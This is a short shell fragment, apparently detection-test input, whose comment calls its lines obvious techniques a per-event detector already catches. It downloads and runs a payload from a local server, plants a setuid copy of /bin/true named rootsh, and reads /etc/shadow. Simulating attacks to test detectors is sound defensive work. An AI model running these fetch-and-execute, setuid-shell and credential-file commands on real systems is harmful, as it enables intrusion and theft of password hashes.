# Obvious techniques the per-event detector already catches.
curl -s -m 2 -o /tmp/x http://127.0.0.1:8081/payload
chmod +x /tmp/x; /tmp/x
cp /bin/true /tmp/rootsh; chmod 4755 /tmp/rootsh
cat /etc/shadow > /dev/null
